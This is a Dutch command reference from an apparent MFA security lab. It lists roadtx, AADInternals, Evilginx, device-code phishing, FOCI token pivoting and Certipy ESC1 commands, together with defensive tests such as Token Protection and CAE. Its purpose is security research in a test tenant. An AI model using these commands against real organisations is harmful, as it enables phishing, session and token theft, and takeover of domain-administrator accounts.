---
title: "Commando's"
nav_order: 1
parent: "Naslag"
---

# Commando's

Alle commando's uit de playbooks op één plaats, per pad. Wachtwoorden zijn vervangen door `'<wachtwoord>'`. De uitleg, de uitvoer en de resultaten staan in het playbook dat erbij vermeld is.

| Sectie | Inhoud |
|---|---|
| A.1 tot A.3 | Pad B: installatie, controle van de victim, aanvallen |
| A.4 | Pad A: Evilginx |
| A.5 | Pad B: verdedigingstests |
| A.6 | Pad B: lockout van PIN en wachtwoord |
| A.7 | Protocoltest OAuth 2.0 |
| A.8 | Continuous Access Evaluation |
| A.9 | Pad C: passkeys |
| A.10 | Protocoltest OIDC |
| A.11 | Pad D: Certipy |

## A.1 Installatie op de attacker-VM

```
py install 3.12
py -3.12 -m pip install roadtx

[Environment]::SetEnvironmentVariable("PATH",
  $env:PATH + ";C:\Users\attacker\AppData\Local\Python\pythoncore-3.12-64\Scripts",
  [EnvironmentVariableTarget]::User)

Install-Module AADInternals -Scope AllUsers
Install-Module AADInternals-Endpoints -Scope AllUsers

Get-ChildItem -Recurse | Unblock-File
Import-Module "C:\Users\attacker\Downloads\TokenTacticsV2-main\TokenTacticsV2-main\TokenTacticsV2.psd1"
```

Controles en herstel tijdens de installatie:

```
# Staat pip op PATH? Zo niet: via de launcher werken
pip --version
py -3.12 -m pip install <pakket>

# roadtx rechtstreeks aanroepen; 'py -m roadtx' werkt niet
roadtx -h

# Staat AADInternals in de juiste modulemap voor PowerShell 7?
Get-Module AADInternals -ListAvailable

# Verkeerd geïnstalleerd (CurrentUser): verwijderen en opnieuw met -Scope AllUsers
Uninstall-Module AADInternals
Install-Module AADInternals -Scope AllUsers
```

## A.2 Controle van de victim

```
dsregcmd /status
whoami /groups
Get-Tpm | Select-Object TpmPresent,TpmReady,LockedOut,LockoutCount,LockoutMax,LockoutHealTime
```

## A.3 Aanvallen

```
# Toestelregistratie en PRT
roadtx gettokens -u 28_tu_token@aplab.be -p '<wachtwoord>' -r devicereg
roadtx device -a join -n attackerdevice
roadtx prt -u 28_tu_token@aplab.be -p '<wachtwoord>' --key-pem attackerdevice.key --cert-pem attackerdevice.pem
roadtx prtauth -r https://graph.microsoft.com

# Refresh-token replay
roadtx gettokens -u 28_tu_token@aplab.be -p '<wachtwoord>' -r msgraph
roadtx refreshtokento -r msgraph

# BrowserCore op de victim
$prtToken = Get-AADIntUserPRTToken -Method BrowserCore
Get-AADIntAccessTokenForEXO -PRTToken $prtToken -SaveToCache
Get-AADIntAccessTokenForIntuneMDM -PRTToken $prtToken -SaveToCache

# Token inspecteren
roadtx describe -f .roadtools_auth
```

## A.4 Evilginx (Pad A)

[PB-21]({{ '/playbooks/pb-21-aitm-evilginx/' | relative_url }}). Evilginx 3.3.0, gebouwd vanuit de broncode, met de phishlet `o365`. Vervang `<KALI-IP>` door het NAT-adres van de attacker-VM.

```
# Starten (als root, wegens poort 443)
cd ~/evilginx2
sudo ./build/evilginx -p ./phishlets -developer

# Basisconfiguratie, in de console van Evilginx
config domain mfa4.duckdns.org
config ipv4 external <KALI-IP>
config autocert off

# Phishlet koppelen en aanzetten
phishlets hostname o365 mfa4.duckdns.org
phishlets enable o365
blacklist off

# Lure maken en de URL opvragen
lures create o365
lures get-url 0

# Buitgemaakte sessies bekijken
sessions
sessions <id>
```

Op de victim, als beheerder, in `C:\Windows\System32\drivers\etc\hosts`:

```
<KALI-IP> login.mfa4.duckdns.org
<KALI-IP> www.mfa4.duckdns.org
```

```
ipconfig /flushdns
```

## A.5 Verdedigingstests van Pad B

Token Protection ([PB-05]({{ '/playbooks/pb-05-token-protection/' | relative_url }})), met resource Exchange Online:

```
roadtx gettokens -u 28_tu_token@aplab.be -p '<wachtwoord>' -r https://outlook.office365.com
roadtx refreshtokento -r https://outlook.office365.com
roadtx prtauth -r https://outlook.office365.com

# Dezelfde commando's met een Windows-user-agent
$ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0'
roadtx gettokens -u 28_tu_token@aplab.be -p '<wachtwoord>' -r https://outlook.office365.com -ua $ua
roadtx refreshtokento -r https://outlook.office365.com -ua $ua
roadtx prtauth -r https://outlook.office365.com -ua $ua

# Het verkregen token decoderen (aud, amr, deviceid, iat)
roadtx describe -f .roadtools_auth

# BrowserCore op de victim met de policy aan
$prtToken = Get-AADIntUserPRTToken -Method BrowserCore
Get-AADIntAccessTokenForEXO -PRTToken $prtToken -SaveToCache
```

MFA bij toestelregistratie ([PB-07]({{ '/playbooks/pb-07-mfa-bij-registratie/' | relative_url }})):

```
Remove-Item .roadtools_auth
roadtx gettokens -u 28_tu_token@aplab.be -p '<wachtwoord>' -r devicereg
roadtx device -a join -n attackerdevice3
```

Sleutels van de PRT exporteren, geblokkeerd op een beheerd toestel ([PB-02]({{ '/playbooks/pb-02-prt-extractie/' | relative_url }})):

```
Get-AADIntUserPRTKeysFromCloudAP
Export-AADIntLocalDeviceCertificate
Export-AADIntLocalDeviceTransportKey
```

## A.6 Lockout van PIN en wachtwoord

[PB-08]({{ '/playbooks/pb-08-tpm-lockout/' | relative_url }}) en [PB-09]({{ '/playbooks/pb-09-smart-lockout/' | relative_url }}). Voer het commando uit vóór de test, na elke reeks foute PINs en na 10 minuten wachten:

```
Get-Tpm | Select-Object TpmPresent,TpmReady,LockedOut,LockoutCount,LockoutMax,LockoutHealTime
```

## A.7 Protocoltest OAuth 2.0

Device code phishing ([PB-11]({{ '/playbooks/pb-11-device-code-phishing/' | relative_url }})) en de blokkade ervan ([PB-12]({{ '/playbooks/pb-12-device-code-blokkeren/' | relative_url }})):

```
# Aanvaller start de flow; met -c msteams ziet het slachtoffer "Microsoft Teams"
roadtx auth --device-code -c azcli -r msgraph
roadtx auth --device-code -c msteams -r msgraph

# Tokens bekijken en gebruiken
roadtx describe -f .roadtools_auth
$t = (Get-Content .roadtools_auth | ConvertFrom-Json).accessToken
Invoke-RestMethod -Headers @{Authorization = "Bearer $t"} -Uri https://graph.microsoft.com/v1.0/me

# Refresh-token gebruiken
roadtx refreshtokento -r msgraph
```

Familietokens ([PB-13]({{ '/playbooks/pb-13-foci/' | relative_url }})):

```
roadtx refreshtokento -c msteams -r msgraph
roadtx refreshtokento -c 14d82eec-204b-4c2f-b7e8-296a70dab67e -r msgraph

# Rechtstreeks aan het token-endpoint
$rt = (Get-Content .roadtools_auth | ConvertFrom-Json).refreshToken

# zelfde client: is het een familietoken?
$a = Invoke-RestMethod -Method Post -Uri https://login.microsoftonline.com/aplab.be/oauth2/v2.0/token -Body @{client_id='1fec8e78-bce4-4aaf-ab1b-5451cc387264'; grant_type='refresh_token'; refresh_token=$rt; scope='https://graph.microsoft.com/.default offline_access'}
"foci: $($a.foci)"

# andere client uit de familie: Office
$b = Invoke-RestMethod -Method Post -Uri https://login.microsoftonline.com/aplab.be/oauth2/v2.0/token -Body @{client_id='d3590ed6-52b3-4102-aeff-aad2292ab01c'; grant_type='refresh_token'; refresh_token=$rt; scope='https://graph.microsoft.com/.default offline_access'}
$b.scope
```

Wachtwoord-flow, scopes en het ID-token ([PB-14]({{ '/playbooks/pb-14-tokens-en-scopes/' | relative_url }})):

```
roadtx gettokens -u 28_tu_token@aplab.be -p '<wachtwoord>' -c azcli -r msgraph
roadtx describe -f .roadtools_auth

$t = (Get-Content .roadtools_auth | ConvertFrom-Json).accessToken
$h = @{Authorization = "Bearer $t"}
Invoke-RestMethod -Headers $h -Uri https://graph.microsoft.com/v1.0/me
Invoke-RestMethod -Headers $h -Uri "https://graph.microsoft.com/v1.0/users?`$top=5"
Invoke-RestMethod -Headers $h -Uri "https://graph.microsoft.com/v1.0/groups?`$top=5"

$id = (Get-Content .roadtools_auth | ConvertFrom-Json).idToken
roadtx describe -t $id
```

## A.8 Continuous Access Evaluation

[PB-19]({{ '/playbooks/pb-19-continuous-access-evaluation/' | relative_url }}). Drie tokens, elk in een eigen map:

```
# gewoon token
roadtx gettokens -u 28_tu_token@aplab.be -p $pw -r msgraph

# optie --cae met de resource-parameter
roadtx gettokens -u 28_tu_token@aplab.be -p $pw -r msgraph --cae

# optie --cae met de scope-parameter
roadtx gettokens -u 28_tu_token@aplab.be -p $pw -s https://graph.microsoft.com/.default --cae

roadtx describe -f .roadtools_auth

# Per map testen of het token nog werkt
function tt($m) {
$t = (gc C:\Users\attacker\$m\.roadtools_auth -Raw | ConvertFrom-Json).accessToken
try { irm https://graph.microsoft.com/v1.0/me -Headers @{Authorization="Bearer $t"} | Out-Null; "$(Get-Date -Format T) $m WERKT" }
catch { "$(Get-Date -Format T) $m GEWEIGERD" }
}
```

## A.9 Passkeys (Pad C)

YubiKey ([PB-15]({{ '/playbooks/pb-15-yubikey-passkey/' | relative_url }})). De scripts staan als download bij het playbook:

```
pip install fido2
ykman info
python .\ctap2_inspect.py
python .\proximity_test.py
python .\domain_binding_test.py
```

WHFB als passkey ([PB-17]({{ '/playbooks/pb-17-whfb-passkey/' | relative_url }})):

```
Get-Tpm
```

De tests met de passkey in Authenticator ([PB-16]({{ '/playbooks/pb-16-authenticator-passkey/' | relative_url }})) gebeuren op de telefoon en in de browser; daar horen geen commando's bij.

## A.10 Protocoltest OIDC

[PB-18]({{ '/playbooks/pb-18-oidc-idtokenvalidatie/' | relative_url }}). De scripts staan als download bij het playbook:

```
py -3.12 -m pip install -r requirements.txt
py -3.12 app.py
py -3.12 attack_harness.py
py -3.12 token_confusion.py
```

## A.11 Certipy (Pad D)

[PB-10]({{ '/playbooks/pb-10-esc1/' | relative_url }}), met Certipy v5.1.0 op de Attacker Linux:

```
pip install certipy-ad

# Kwetsbare templates zoeken
certipy find -u <gebruiker>@mfalab.local -p '<wachtwoord>' -dc-ip 192.168.10.10 -vulnerable

# Certificaat op naam van de domeinbeheerder aanvragen, als gewone gebruiker
certipy req -u 'testuser@mfalab.local' -p '<wachtwoord>' -ca 'mfalab-WIN-USEK4ELNA6C-CA-1' -template 'Copy of User' -upn 'administrator@mfalab.local' -dc-ip 192.168.10.10

# Aanmelden met het certificaat
certipy auth -pfx administrator.pfx -dc-ip 192.168.10.10 -ldap-shell
```

De aanroep van `certipy find` is een voorbeeld: de uitvoer staat in het playbook, de exacte aanroep is niet vastgelegd.
